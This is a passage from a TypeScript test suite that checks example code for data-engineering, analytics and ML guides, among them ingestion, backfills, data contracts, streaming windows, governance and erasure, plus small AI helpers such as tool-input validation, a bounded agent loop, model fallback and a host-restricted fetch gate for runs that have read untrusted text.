    const limits = { answers: 500, earlyLook: 50, errors: 0.05, badShare: 0.1, costRatio: 1.2 };
    const fine = { answers: 600, harm: 0, errors: 5, badShare: [0.03, 0.07], costRatio: 1 };
    const go = (change: Code, by = '') => nextStep(0.01, { ...fine, ...change }, limits, by);
    expect(go({})).toMatchObject({ go: 'ask', share: 0.01 });
    expect(go({}, 'Rae')).toMatchObject({ go: 'on', share: 0.1 });
    expect(go({ harm: 1, answers: 1 }, 'Rae')).toMatchObject({ go: 'back', share: 0 });
    expect(go({ answers: 60, errors: 30 }, 'Rae')).toMatchObject({ go: 'back', why: 'errors' });
    expect(go({ answers: 60, errors: 1 }, 'Rae').go).toBe('wait');
    expect(go({ badShare: [0.12, 0.2] }, 'Rae')).toMatchObject({ go: 'back', why: 'quality' });
    expect(go({ badShare: [0.05, 0.15] }, 'Rae').go).toBe('wait');
    expect(go({ costRatio: 2 }, 'Rae')).toMatchObject({ go: 'wait', why: 'cost' });
    expect(nextStep(1, fine, limits, 'Rae').share).toBe(1);
  });

  it('machine learning: a feature from the future is caught, and shuffled labels bring the score down to chance', async () => {
    const { splitByTime, leaking, atTop } = await code('ai/machine-learning/baseline-leakage');
    const random = chance(21);
    const dayOf = (n: number) => new Date(Date.UTC(2026, 0, 1 + n)).toISOString().slice(0, 10);
    const rows = Array.from({ length: 2000 }, (_, i) => {
      const quiet = Math.floor(random() * 120);
      const label = random() < (quiet > 60 ? 0.6 : 0.05);
      return { id: i, at: dayOf(i % 200), quiet, label, leftOn: dayOf((i % 200) + 20) };
    });
    const { train, test } = splitByTime(rows, dayOf(100), 30);
    expect(train.length).toBeGreaterThan(0);
    expect(train.every((r: Code) => Date.parse(r.at) + 30 * 864e5 <= Date.parse(dayOf(100)))).toBe(true);
    expect(test.every((r: Code) => r.at >= dayOf(130))).toBe(true);
    expect(leaking(rows, { quiet: (r: Code) => r.at })).toEqual([]);
    expect(leaking(rows, { quiet: (r: Code) => r.at, callsAfter: (r: Code) => r.leftOn })).toEqual(['callsAfter']);
    const rule = atTop(test, (r: Code) => r.quiet, 100);
    const base = test.filter((r: Code) => r.label).length / test.length;
    expect(rule.precision).toBeGreaterThan(base + 0.15);
    const mixed = shuffled(
      test.map((r: Code) => r.label),
      random,
    );
    const shuffledRows = test.map((r: Code, i: number) => ({ ...r, label: mixed[i] }));
    expect(Math.abs(atTop(shuffledRows, (r: Code) => r.quiet, 100).precision - base)).toBeLessThan(0.15);
  });
});

describe('the data guides', () => {
  it('history: a sale keeps the region of its day, versions never overlap, a second load changes nothing', () => {
    const s = sql('data/modelling/grain-and-history', [0]);
    const load = (day: string, now: Record<string, string>) => {
      s.db.exec('DELETE FROM customer_now');
      for (const [c, r] of Object.entries(now)) s.db.prepare('INSERT INTO customer_now VALUES (?, ?)').run(c, r);
      return s.whole(() => s.run(1, { day }) + s.run(2, { day }));
    };
    expect(load('2026-01-01', { ann: 'north', bo: 'south' })).toBe(2);
    expect(load('2026-02-01', { ann: 'west', bo: 'south' })).toBe(2);
    expect(load('2026-02-01', { ann: 'west', bo: 'south' })).toBe(0);
    expect(load('2026-03-01', { ann: 'north', bo: 'south', cy: 'east' })).toBe(3);
    const sales = [
      ['1', 'ann', '2026-01-31', 100],
      ['2', 'ann', '2026-02-01', 10],
      ['3', 'ann', '2026-03-05', 1],
      ['4', 'bo', '2026-02-15', 1000],
      ['5', 'dee', '2026-02-15', 5],
    ] as const;
    for (const r of sales) s.db.prepare('INSERT INTO sale VALUES (?, ?, ?, ?)').run(...r);
    expect(s.all(3)).toEqual([
      { region: 'north', cents: 101 },
      { region: 'south', cents: 1000 },
      { region: 'unknown', cents: 5 },
      { region: 'west', cents: 10 },
    ]);
    const overlaps = s.ask(`SELECT 1 FROM customer_history a JOIN customer_history b
      ON a.customer = b.customer AND a.valid_from < b.valid_from AND a.valid_to > b.valid_from`);
    expect(overlaps).toEqual([]);
    expect(
      s.ask(`SELECT customer FROM customer_history WHERE valid_to = '9999-12-31' GROUP BY 1 HAVING count(*) <> 1`),
    ).toEqual([]);
  });

  it('schema changes: a rename breaks both sides, an optional column none', async () => {
    const { changes } = await code('data/modelling/schema-evolution');
    const before = {
      id: { type: 'integer', required: true },
      mail: { type: 'text', required: true },
      state: { type: 'text', required: true, values: ['new', 'paid'] },
    };
    const breaks = (after: Code) => [...new Set((changes(before, after) as Code[]).flatMap((c) => c.breaks))].sort();
    expect(changes(before, before)).toEqual([]);
    expect(breaks({ ...before, note: { type: 'text', required: false } })).toEqual([]);
    const { mail, ...rest } = before;
    expect(breaks({ ...rest, email: mail })).toEqual(['new readers', 'old readers']);
    expect(breaks({ ...before, id: { type: 'number', required: true } })).toEqual(['old readers']);
    expect(breaks({ ...before, id: { type: 'text', required: true } })).toEqual(['new readers', 'old readers']);
    expect(breaks({ ...before, state: { ...before.state, values: ['new', 'paid', 'void'] } })).toEqual(['old readers']);
    expect(breaks({ ...before, state: { ...before.state, values: ['paid'] } })).toEqual(['new readers']);
    expect(breaks({ ...before, mail: { type: 'text', required: false } })).toEqual(['old readers']);
  });

  it('ingestion: crashes, repeats and any order end in the same table, deletes too', () => {
    const changes = [
      { id: 'a', name: 'Ash', cents: 100, version: 1, deleted: 0 },
      { id: 'b', name: 'Birch', cents: 200, version: 2, deleted: 0 },
      { id: 'a', name: 'Ash bowl', cents: 150, version: 3, deleted: 0 },
      { id: 'b', name: null, cents: null, version: 4, deleted: 1 },
      { id: 'c', name: 'Cedar', cents: 300, version: 5, deleted: 0 },
      { id: 'c', name: 'Cedar', cents: 310, version: 6, deleted: 0 },
    ];
    const id = 'data/ingestion/cursor-deletes';
    const table = (s: ReturnType<typeof sql>) => s.ask('SELECT * FROM product ORDER BY id');
    const plain = sql(id, [0]);
    for (const c of changes) plain.run(1, c);
    const want = table(plain);
    expect(want.filter((r) => !r.deleted)).toEqual([
      { id: 'a', name: 'Ash bowl', cents: 150, version: 3, deleted: 0 },
      { id: 'c', name: 'Cedar', cents: 310, version: 6, deleted: 0 },
    ]);
    const random = chance(3);
    for (let i = 0; i < 100; i++) {
      const s = sql(id, [0]);
      for (const c of shuffled([...changes, ...changes], random)) s.run(1, c);
      expect(table(s)).toEqual(want);
    }
    // Stopped after each statement in turn, then started again from the saved place, two changes a batch.
    const batches = [changes.slice(0, 2), changes.slice(2, 4), changes.slice(4)];
    for (let stopAt = 0; stopAt < 9; stopAt++) {
      const s = sql(id, [0]);
      let n = 0;
      const load = (mayStop: boolean) => {
        const at = Number(s.ask('SELECT max(position) AS p FROM cursor')[0]!.p ?? 0);
        for (const [i, batch] of batches.entries()) {
          if (i < at) continue;
          s.whole(() => {
            for (const step of [
              ...batch.map((c) => () => s.run(1, c)),
              () => s.run(2, { source: 'shop', position: i + 1 }),
            ]) {
              step();
              if (mayStop && n++ === stopAt) throw new Error('stopped');
            }
          });
        }
      };
      expect(() => load(true)).toThrow('stopped');
      load(false);
      expect(table(s), `stopped at ${stopAt}`).toEqual(want);
    }
    plain.run(2, { source: 'shop', position: 5 });
    plain.run(2, { source: 'shop', position: 3 });
    expect(plain.ask('SELECT position FROM cursor')).toEqual([{ position: 5 }]);
  });

  it('backfill: 30 days at once equal 30 daily runs, and a broken run leaves the old day', () => {
    const id = 'data/orchestration/idempotent-backfill';
    const day = (n: number) => new Date(Date.UTC(2026, 0, 1 + n)).toISOString().slice(0, 10);
    const span = { from: day(0), to: day(29) };
    const make = () => {
      const s = sql(id, [0]);
      const put = s.db.prepare('INSERT INTO raw_order VALUES (?, ?, ?, ?)');
      for (let i = 0; i < 300; i++) put.run(`o${i}`, day(i % 30), i % 3 ? 'harbour' : 'mill', 100 + i);
      const job = (d: string, code = 'v1') => s.whole(() => [1, 2, 3].forEach((i) => s.run(i, { day: d, code })));
      const all = () =>
        createHash('sha256')
          .update(JSON.stringify(s.ask('SELECT * FROM sales_by_day ORDER BY day, shop')))
          .digest('hex');
      const open = (code = 'v1') => s.all(4, { ...span, code }).map((r) => r.day as string);
      return { ...s, job, digest: all, open };
    };
    const daily = make();
    expect(daily.open()).toHaveLength(30);
    for (let i = 0; i < 30; i++) daily.job(day(i));
    const once = daily.digest();
    daily.job(day(7));
    expect(daily.digest()).toBe(once);
    const back = make();
    for (const d of shuffled(back.open(), chance(9))) back.job(d);
    expect(back.digest()).toBe(once);
    expect(back.open()).toEqual([]);
    expect(back.open('v2')).toHaveLength(30);
    expect(back.ask('SELECT sum(cents) AS c FROM sales_by_day')).toEqual(
      back.ask('SELECT sum(cents) AS c FROM raw_order'),
    );
    // Broken between the delete and the insert.
    expect(() =>
      back.whole(() => {
        back.run(1, { day: day(7) });
        throw new Error('stopped');
      }),
    ).toThrow('stopped');
    expect(back.digest()).toBe(once);
  });

  it('data quality: six kinds of bad delivery, each with its reason, and no row lost', async () => {
    const { receive } = await code('data/quality/contracts-quarantine');
    const contract = {
      owner: 'shop team',
      key: 'id',
      rows: [2, 100],
      maxBad: 0.3,
      dueHours: 2,
      fields: {
        id: { type: 'text' },
        cents: { type: 'integer', min: 0 },
        day: { type: 'day' },
        state: { type: 'text', values: ['paid', 'void'] },
        note: { type: 'text', optional: true },
      },
    };
    const row = (n: number, change: Code = {}) => ({
      id: `s${n}`,
      cents: n,
      day: '2026-02-28',
      state: 'paid',
      ...change,
    });
    const rows = Array.from({ length: 10 }, (_, i) => row(i));
    const expected = '2026-03-01T06:00:00Z';
    const now = Date.parse(expected) + 3 * 36e5;
    const take = (list: Code[], more: Code = {}) =>
      receive({ rows: list, arrived: true, expected, ...more }, contract, now);
    expect(take(rows)).toMatchObject({ state: 'taken', bad: [] });
    const mixed = take([
      ...rows,
      row(1),
      row(11, { cents: '5' }),
      row(12, { day: '2026-02-30' }),
      row(13, { state: null }),
    ]);
    expect(mixed.state).toBe('taken');
    expect(mixed.good.length + mixed.bad.length).toBe(14);
    expect(mixed.bad.map((b: Code) => b.why.join())).toEqual([
      'id: twice',
      'cents: not integer',
      'day: not day',
      'state: empty',
    ]);
    expect(take(rows.map(({ cents, ...r }) => ({ ...r, amount: cents })))).toMatchObject({
      state: 'stopped',
      why: 'column missing: cents',
      owner: 'shop team',
      good: [],
    });
    expect(take([])).toMatchObject({ state: 'stopped', why: 'only 0 rows' });
    expect(take([], { arrived: false })).toMatchObject({ state: 'stopped', why: 'late' });
    expect(receive({ rows: [], arrived: false, expected }, contract, Date.parse(expected)).state).toBe('waiting');
    expect(take(rows.map((r, i) => (i % 2 ? r : { ...r, cents: -1 })))).toMatchObject({
      state: 'stopped',
      why: 'too many bad rows',
      good: [],
    });
    expect(take(Array.from({ length: 101 }, (_, i) => row(i))).state).toBe('stopped');
  });

  it('streaming: any order within the wait gives the batch result, and a restart loses and doubles nothing', async () => {
    const { windows } = await code('data/streaming/windows-watermarks');
    const random = chance(17);
    const size = 60;
    const wait = 100;
    const events = Array.from({ length: 200 }, (_, i) => ({
      id: `e${i}`,
      at: i * 5,
      key: i % 2 ? 'x' : 'y',
      value: i,
    }));
    const end = { id: 'end', at: 1e6, key: 'x', value: 0 };
    const batch: Record<number, Record<string, number>> = {};
    for (const e of events) {
      const w = (batch[Math.floor(e.at / size) * size] ??= {});
      w[e.key] = (w[e.key] ?? 0) + e.value;
    }
    for (let round = 0; round < 100; round++) {
      // Each arrives up to 90 later than it happened, and one in ten arrives twice.
      const arriving = [...events, ...events.filter(() => random() < 0.1)]
        .map((e) => ({ e, when: e.at + random() * 90 }))
        .sort((a, b) => a.when - b.when)
        .map((x) => x.e);
      let w = windows({ size, wait });
      const out: Record<number, Code> = {};
      let late = 0;
      let saved = w.save();
      const log = [...arriving, end];
      const from = round % log.length;
      for (let p = 0; p < log.length; p++) {
        const got = w.take(log[p], p);
        for (const c of got.closed) {
          expect(out[c.from]).toBeUndefined();
          out[c.from] = c.sums;
        }
        if (got.late) late++;
        saved = w.save();
        if (p === from) {
          // Dies here: a new one starts from what was saved and reads the last ten again.
          w = windows({ size, wait, state: JSON.parse(JSON.stringify(saved)) });
          for (let again = Math.max(0, p - 10); again <= p; again++)
            expect(w.take(log[again], again)).toEqual({ closed: [], late: null });
        }
      }
      expect(late).toBe(0);
      expect(out).toEqual(batch);
    }
    const w = windows({ size, wait });
    w.take({ id: 'a', at: 0, key: 'x', value: 1 }, 0);
    expect(w.take({ id: 'b', at: 500, key: 'x', value: 1 }, 1).closed).toEqual([{ from: 0, sums: { x: 1 } }]);
    const after = { id: 'c', at: 10, key: 'x', value: 1 };
    expect(w.take(after, 2)).toEqual({ closed: [], late: after });
  });

  it('files: the usual query skips most of them, and a reader sees the old table or the new one', async () => {
    const { publishDay, openTable } = await code('data/storage-formats/partition-and-snapshot');
    const dir = tempDir();
    const rows = (d: number, n = 50) => Array.from({ length: n }, (_, i) => ({ id: d * 1000 + i, day: d, cents: i }));
    const day = (d: number) => `2026-01-${String(d).padStart(2, '0')}`;
    for (let d = 1; d <= 30; d++) publishDay(dir, day(d), rows(d));
    const whole = openTable(dir).read();
    expect(whole.rows).toHaveLength(1500);
    const one = openTable(dir).read({ day: day(9) });
    expect(one.rows).toEqual(rows(9));
    expect(one.bytes / whole.bytes).toBeLessThan(0.1);
    const byId = openTable(dir).read({ id: 9007 });
    expect(byId.rows).toEqual([{ id: 9007, day: 9, cents: 7 }]);
    expect(byId.bytes).toBe(one.bytes);
    for (let i = 0; i < 100; i++) {
      const stop = () => {
        throw new Error('stopped');
      };
      expect(() => publishDay(dir, day(9), rows(9, 3), { beforeSwitch: stop })).toThrow('stopped');
      expect(openTable(dir).read({ day: day(9) }).rows).toHaveLength(50);
    }
    const reader = openTable(dir);
    publishDay(dir, day(9), rows(9, 3));
    expect(reader.read({ day: day(9) }).rows).toHaveLength(50);
    expect(openTable(dir).read({ day: day(9) }).rows).toHaveLength(3);
    publishDay(dir, day(9), []);
    expect(openTable(dir).read().rows).toHaveLength(1450);
    expect(openTable(path.join(dir, 'none')).read().rows).toEqual([]);
  });

  it('SQL: the join that doubles, the one that does not, and the newest row, against a table by hand', () => {
    const s = sql('data/sql-performance/windows-and-fanout', [0]);
    s.db
      .exec(`INSERT INTO orders VALUES (1, 'ann', '2026-01-01', 500), (2, 'ann', '2026-01-02', 0), (3, 'ann', '2026-01-02', 0), (4, 'bo', '2026-01-01', 100);
      INSERT INTO line VALUES (1, 1000), (1, 2000), (2, 300), (4, 50);
      INSERT INTO payment VALUES (1, 3000), (1, 500), (3, 70);`);
    expect(s.all(1)).toEqual([{ lines: 6000, paid: 7000 }]);
    expect(s.all(2)).toEqual([
      { id: 1, due: 3500, paid: 3500 },
      { id: 2, due: 300, paid: 0 },
      { id: 3, due: 0, paid: 70 },
      { id: 4, due: 150, paid: 0 },
    ]);
    expect(s.all(3)).toEqual([
      { customer: 'ann', id: 3 },
      { customer: 'bo', id: 4 },
    ]);
    // The index gives the order the window needs: only the short list at the end is sorted.
    const plan = () => s.ask(`EXPLAIN QUERY PLAN ${s.text(3)}`).map((r) => r.detail as string);
    const sorts = () => plan().filter((d) => d.includes('TEMP B-TREE')).length;
    expect(plan().join('\n')).toContain('USING COVERING INDEX orders_customer');
    expect(sorts()).toBe(1);
    s.db.exec('DROP INDEX orders_customer');
    expect(sorts()).toBe(2);
  });

  it('governance: tags follow the columns, no tag means no, and erasing is checked in every store', async () => {
    const { tagOf, refused, sourcesOf, erase } = await code('data/governance-privacy/tags-and-erasure');
    const columns: Code = {
      'customer.mail': { tag: 'personal' },
      'customer.region': { tag: 'open' },
      'staff.pay': { tag: 'sensitive' },
      'new.column': {},
      'report.contact': { from: ['customer.mail', 'customer.region'] },
      'report.mixed': { from: ['report.contact', 'staff.pay'] },
      'report.count': { from: ['customer.mail'], lowered: { to: 'open', by: 'Rae', why: 'a count over 50 people' } },
      'report.sly': { from: ['customer.mail'], lowered: { to: 'open', by: '', why: '' } },
      'report.newer': { from: ['new.column'] },
      'loop.a': { from: ['loop.b'] },
      'loop.b': { from: ['loop.a'] },
    };
    const tags = Object.fromEntries(Object.keys(columns).map((c) => [c, tagOf(columns, c)]));
    expect(tags).toMatchObject({
      'report.contact': 'personal',
      'report.mixed': 'sensitive',
      'report.count': 'open',
      'report.sly': null,
      'new.column': null,
      'report.newer': null,
      'loop.a': null,
    });
    expect(refused(columns, ['report.contact', 'customer.region', 'new.column', 'nowhere'], [])).toEqual([
      { name: 'report.contact', why: 'personal' },
      { name: 'new.column', why: 'no tag' },
      { name: 'nowhere', why: 'no tag' },
    ]);
    expect(refused(columns, ['report.contact'], ['personal'])).toEqual([]);
    expect(sourcesOf(columns, 'report.mixed')).toEqual(['customer.mail', 'customer.region', 'staff.pay']);
    const store = (name: string, keep = false) => {
      const rows = new Set(['k1', 'k2']);
      return {
        name,
        rows,
        erase: async (k: string) => void (keep || rows.delete(k)),
        count: async (k: string) => Number(rows.has(k)),
      };
    };
    const stores = [store('people'), store('index')];
    expect(await erase('k1', stores, '2026-12-29')).toEqual({ day: '2026-12-29', stores: 2, done: true, left: [] });
    expect(stores.map((s) => [...s.rows])).toEqual([['k2'], ['k2']]);
    const off = {
      name: 'mail tool',
      erase: async () => {
        throw new Error('offline');
      },
      count: async () => 0,
    };
    expect(await erase('k1', [store('people'), store('backup', true), off], '2026-12-29')).toMatchObject({
      done: false,
      left: [
        { store: 'backup', rows: 1 },
        { store: 'mail tool', error: 'offline' },
      ],
    });
  });

  it('run manifest: the same inputs give the same run, and a difference has a name', async () => {
    const { manifest, whyDifferent, stable } = await code('data/reproducibility/run-manifest');
    const dir = tempDir();
    const file = path.join(dir, 'sales.csv');
    writeFileSync(file, 'a,1\n');
    const base = {
      commit: 'abc123',
      clean: true,
      inputs: { sales: file },
      params: { from: '2026-01', top: 5 },
      seed: 4,
      versions: { node: '24.15.0' },
      result: { total: 10 },
    };
    const first = manifest(base);
    expect(manifest({ ...base, params: { top: 5, from: '2026-01' } })).toEqual(first);
    expect(whyDifferent(first, manifest({ ...base, result: { total: 11 } }))).toEqual(['result']);
    expect(whyDifferent(first, manifest({ ...base, versions: { node: '24.16.0' } }))).toEqual(['versions.node']);
    writeFileSync(file, 'a,2\n');
    const changed = manifest(base);
    expect(changed.run).not.toBe(first.run);
    expect(whyDifferent(first, changed)).toEqual(['inputs.sales']);
    expect(() => manifest({ ...base, clean: false })).toThrow('commit');
    expect(() => manifest({ ...base, seed: undefined })).toThrow('seed');
    expect(stable({ b: [1, { d: null, c: 'x' }], a: undefined })).toBe('{"a":null,"b":[1,{"c":"x","d":null}]}');
  });

  it('a metric: refunds, staff, two payments and an empty day, against a table by hand', () => {
    const s = sql('data/analytics-metrics/metric-definition', [0, 1]);
    const visit = s.db.prepare('INSERT INTO visit VALUES (?, ?, ?, ?)');
    const sale = s.db.prepare('INSERT INTO sale VALUES (?, ?)');
    visit.run('v1', 'ann', '2026-01-01T10:00:00Z', 0);
    visit.run('v2', 'bo', '2026-01-01T23:59:59Z', 0);
    visit.run('staff', 'cy', '2026-01-01T11:00:00Z', 1);
    for (let i = 0; i < 98; i++) visit.run(`w${i}`, `p${i}`, '2026-01-02T00:00:00Z', 0);
    sale.run('v1', 'paid');
    sale.run('v1', 'paid');
    sale.run('v2', 'refunded');
    sale.run('staff', 'paid');
    sale.run('w5', 'paid');
    expect(s.ask('SELECT * FROM conversion_parts ORDER BY day')).toEqual([
      { day: '2026-01-01', visits: 2, converted: 1 },
      { day: '2026-01-02', visits: 98, converted: 1 },
    ]);
    expect(s.all(2, { from: '2026-01-01', to: '2026-01-03' })).toEqual([{ converted: 2, visits: 100, rate: 0.02 }]);
    expect(s.all(2, { from: '2026-02-01', to: '2026-02-03' })[0]!.rate).toBeNull();
  });

  it('experiment size: known sizes, 5% false finds and 80% real ones in made-up data', async () => {
    const { peopleNeeded, splitIsOff, difference } = await code('data/analytics-metrics/experiment-size');
    expect([peopleNeeded(0.1, 0.12), peopleNeeded(0.1, 0.11), peopleNeeded(0.12, 0.1)]).toEqual([3841, 14751, 3841]);
    expect(splitIsOff(50_000, 48_500).off).toBe(true);
    expect(splitIsOff(50_000, 49_800).off).toBe(false);
    expect(splitIsOff(9000, 1000, 0.9).off).toBe(false);
    const random = chance(99);
    const n = peopleNeeded(0.3, 0.4);
    const hits = (rate: number) => {
      let h = 0;
      for (let i = 0; i < n; i++) if (random() < rate) h++;
      return h;
    };
    const finds = (a: number, b: number, runs: number) => {
      let found = 0;
      for (let i = 0; i < runs; i++) {
        const { range } = difference(hits(a), n, hits(b), n);
        if (range[0] > 0 || range[1] < 0) found++;
      }
      return found / runs;
    };
    const none = finds(0.3, 0.3, 2000);
    expect(none).toBeGreaterThan(0.03);
    expect(none).toBeLessThan(0.07);
    const real = finds(0.3, 0.4, 2000);
    expect(real).toBeGreaterThan(0.77);
    expect(real).toBeLessThan(0.84);
  });

  it('freshness and cost: an empty table is no good news, and a pipeline nobody reads comes first', async () => {
    const { freshness, stuck, costTable } = await code('data/cost-operations/cost-and-freshness');
    const hour = 3_600_000;
    const now = 1000 * hour;
    const promise = { warnHours: 6, errorHours: 12, owner: 'Rae', firstStep: 'look at the loader' };
    const at = (hours: number) => freshness(now - hours * hour, promise, now).state;
    expect([at(1), at(6), at(7), at(12), at(13), at(-1)]).toEqual(['fine', 'fine', 'warn', 'warn', 'error', 'error']);
    expect(freshness(null, promise, now)).toMatchObject({ state: 'error', why: 'empty', owner: 'Rae' });
    const past = [10, 12, 11, 100, 9].map((m) => ({ started: 0, ended: m * 60_000 }));
    expect(stuck({ started: now - 34 * 60_000 }, past, now)).toBe(true);
    expect(stuck({ started: now - 32 * 60_000 }, past, now)).toBe(false);
    expect(stuck({ started: 0, ended: now }, past, now)).toBe(false);
    const runs = [
      { pipeline: 'daily', day: '1', cost: 5 },
      { pipeline: 'daily', day: '2', cost: 5 },
      { pipeline: 'old', day: '1', cost: 1 },
      { pipeline: 'rare', day: '1', cost: 8 },
    ];
    const table = costTable(runs, { daily: 10, rare: 1 }, { daily: 'Rae', rare: 'Rae' }) as Code[];
    expect(table.map((r) => [r.pipeline, r.cost, r.owner])).toEqual([
      ['old', 1, 'NOBODY'],
      ['rare', 8, 'Rae'],
      ['daily', 10, 'Rae'],
    ]);
    expect(table.reduce((n, r) => n + r.cost, 0)).toBe(19);
  });
});

describe('the review of unfinished work', () => {
  it('never says "go on" while something is open', async () => {
    const { review } = await code('custom/quality/unfinished-review');
    const person = { by: 'person', must: true, answer: 'yes', who: 'Rae', note: 'a stranger could repeat it' };
    const speed = { what: 'loads fast', by: 'number', must: true, limit: 2.5, value: 1.8 };
    const offer = { ...person, what: 'offer is clear' };
    const phone = { ...person, what: 'phone layout', answer: 'not looked at' };
    const sheet = (items: Code[], missing: Code[] = []) => review({ stage: 'draft', question: 'q', items, missing });
    const draft = sheet(
      [speed, offer, phone],
      [
        { what: 'payment', blocks: true },
        { what: 'imprint', blocks: false },
      ],
    );
    expect(draft).toMatchObject({
      verdict: 'not decided',
      open: ['phone layout'],
      blocking: ['payment'],
      later: ['imprint'],
      usable: ['loads fast', 'offer is clear'],
    });
    expect(sheet([speed, offer]).verdict).toBe('go on');
    expect(sheet([]).verdict).toBe('not decided');
    expect(sheet([{ ...speed, value: 3 }, phone])).toMatchObject({ verdict: 'change it', no: ['loads fast'] });
    for (const bad of [
      { who: '' },
      { note: '' },
      { who: '  ' },
      { note: ' \n' },
      { who: true },
      { answer: 'sure' },
      { answer: undefined },
    ])
      expect(sheet([speed, { ...offer, ...bad }]).verdict).toBe('not decided');
    expect(sheet([{ ...speed, value: undefined }]).verdict).toBe('not decided');
    // Each check left out in turn.
    const full = [speed, offer, { ...person, what: 'words' }, { ...person, what: 'safe' }];
    expect(sheet(full).verdict).toBe('go on');
    for (const i of full.keys())
      expect(sheet(full.map((x, n) => (n === i ? { ...x, answer: undefined, value: undefined } : x))).verdict).toBe(
        'not decided',
      );
  });
});

describe('exactly at the limits the guides name', () => {
  it('in the AI guides', async () => {
    const { takeCall } = await code('ai/structured-output-tools/validate-before-acting');
    const tools = {
      t: {
        fields: { on: { type: 'boolean' }, n: { type: 'integer', min: 1, max: 5 }, s: { type: 'string', max: 3 } },
        allowed: () => true,
      },
    };
    const call = (change: Code) => {
      const got = takeCall({ stop: 'tool_use', name: 't', input: { on: true, n: 5, s: 'abc', ...change } }, tools, {});
      return got.ok ? 'ok' : got.why;
    };
    expect([call({}), call({ n: 1 }), call({ n: 6 }), call({ s: 'abcd' }), call({ on: 'true' })]).toEqual([
      'ok',
      'ok',
      'too_big',
      'too_big',
      'wrong_type',
    ]);

    const { chunk } = await code('ai/retrieval/chunk-rank-cite');
    expect(chunk({ id: 'd', text: 'ab\ncd' }, 5)).toHaveLength(1);
    expect(chunk({ id: 'd', text: 'abcdefgh' }, 5).map((p: Code) => p.text)).toEqual(['abcde', 'fgh']);

    const { compare } = await code('ai/evaluation/compare-two-versions');
    const less = Array.from({ length: 50 }, (_, id) => ({ id, before: 1, after: 0.75 }));
    expect(compare(less, { loss: 0.25 }).verdict).toBe('worse');
    expect(
      compare(
        less.map((c) => ({ ...c, after: 1 })),
        { loss: 0.25 },
      ).verdict,
    ).toBe('no worse');

    const { runAgent } = await code('ai/agents/bounded-loop');
    let asked = 0;
    const next = async () => ({ tool: 'look', input: 1, cost: 1, ask: asked++ });
    const limits = { steps: 9, ms: 100, cost: 9, repeats: 9 };
    const go = async (change: Code, now = () => 0) => {
      asked = 0;
      const end = await runAgent({
        next,
        now,
        approve: async () => null,
        tools: { look: { kind: 'read', run: async () => 1 } },
        limits: { ...limits, ...change },
      });
      return [end.state, asked, end.history.length];
    };
    expect(await go({ cost: 2 })).toEqual(['out of budget', 2, 2]);
    expect(await go({ repeats: 2 })).toEqual(['going in circles', 3, 2]);
    let t = -50;
    expect(await go({}, () => (t += 50))).toEqual(['out of time', 1, 1]);

    const { gate } = await code('ai/safety-injection/untrusted-text');
    const run = { tainted: true, hosts: ['docs.example.com'], tools: { get: { effect: 'fetch' } } };
    const get = (start: string) => gate({ name: 'get', input: { url: `${start}docs.example.com/` } }, run);
    expect(['https://', 'http://', 'https://who@', 'https://:pass@'].map(get)).toEqual([
      'run',
      'refuse',
      'refuse',
      'refuse',
    ]);

    const { choose, withFallback } = await code('ai/model-choice-fallback/pick-and-fall-back');
    const at = { model: 'm', low: 0.8, p95Ms: 5000, costPerGood: 0.05 };
    expect(choose([at], { score: 0.8, ms: 5000, cost: 0.05 })).toBe(at);
    let now = 10;
    let tries = 0;
    let gone = true;
    const ask = withFallback(
      [
        {
          name: 'main',
          ask: async () => {
            tries++;
            if (gone) throw new Error('no line');
            return 'x';
          },
        },
      ],
      { failures: 1, restMs: 100, now: () => now },
    );
    expect((await ask('q')).tried).toEqual(['main: no connection']);
    now = 109;
    expect((await ask('q')).tried).toEqual(['main: resting']);
    now = 110;
    gone = false;
    // After the rest a single question tries it; another at the same moment goes past.
    const both = await Promise.all([ask('q'), ask('q')]);
    expect(both.map((r) => r.answer)).toEqual(['x', null]);
    expect(tries).toBe(2);

    const { watch, toCase } = await code('ai/monitoring/traces-and-drift');
    const marks = (good: number, bad: number) => [...Array(good).fill(true), ...Array(bad).fill(false)];
    expect(watch(marks(49, 0), { line: 0.5 }).state).toBe('too few');
    expect(watch(marks(50, 0), { line: 0.5 }).state).toBe('fine');
    // Worked out apart from this: the 95% range for 8 of 10 ends at 94.3%.
    expect(watch(marks(8, 2), { line: 0.5, least: 1, z: 1.96 }).top).toBeCloseTo(0.943, 3);
    const review = { reviewer: 'Rae', expected: '30 days', cleaned: true };
    for (const gap of ['reviewer', 'expected', 'cleaned'])
      expect(() => toCase({ id: 1 }, { ...review, [gap]: '' })).toThrow();
    for (const gap of ['reviewer', 'expected'])
      expect(() => toCase({ id: 1 }, { ...review, [gap]: '  ' })).toThrow('not reviewed');

    const { nextStep } = await code('ai/monitoring/staged-rollout');
    const limit = { answers: 100, earlyLook: 100, errors: 0.05, badShare: 0.1, costRatio: 1.2 };
    const seen = { answers: 100, harm: 0, errors: 5, badShare: [0.1, 0.1], costRatio: 1.2 };
    expect(nextStep(0.1, seen, limit, 'Rae')).toMatchObject({ go: 'on', share: 0.5 });
    expect(nextStep(0.1, { ...seen, errors: 6 }, limit, 'Rae')).toMatchObject({ go: 'back', why: 'errors' });
    expect(nextStep(0.1, seen, limit, '  ').go).toBe('ask');

    const { splitByTime } = await code('ai/machine-learning/baseline-leakage');
    const rows = ['2026-01-01', '2026-01-02', '2026-01-20', '2026-01-21'].map((day) => ({ at: day }));
    const split = splitByTime(rows, '2026-01-11', 10);
    expect([split.train, split.test]).toEqual([[rows[0]], [rows[3]]]);
  });

  it('in the data guides', async () => {
    const s = sql('data/modelling/grain-and-history', [0]);
    expect(() => s.db.exec("INSERT INTO customer_history VALUES ('a', 'north', '2026-01-01', '2026-01-01')")).toThrow(
      'CHECK',
    );
    // A second change on the day a version began leaves that version as it is, and never an empty one.
    s.db.exec("INSERT INTO customer_history (customer, region, valid_from) VALUES ('a', 'north', '2026-01-01')");
    s.db.exec("INSERT INTO customer_now VALUES ('a', 'south')");
    expect(s.run(1, { day: '2026-01-01' })).toBe(0);

    const feed = sql('data/ingestion/cursor-deletes', [0]);
    const change = { id: 'a', name: 'first', cents: 1, version: 1, deleted: 0 };
    feed.run(1, change);
    expect(feed.run(1, { ...change, name: 'other' })).toBe(0);

    const { receive } = await code('data/quality/contracts-quarantine');
    const contract = {
      owner: 'x',
      key: 'id',
      rows: [2, 4],
      maxBad: 0.5,
      dueHours: 2,
      fields: { id: { type: 'text' } },
    };
    const state = (ids: unknown[]) => receive({ rows: ids.map((id) => ({ id })), arrived: true }, contract, 0).state;
    expect([state(['a']), state(['a', 'b']), state(['a', 'b', 'c', 'd']), state(['a', 'b', 'c', 'd', 'e'])]).toEqual([
      'stopped',
      'taken',
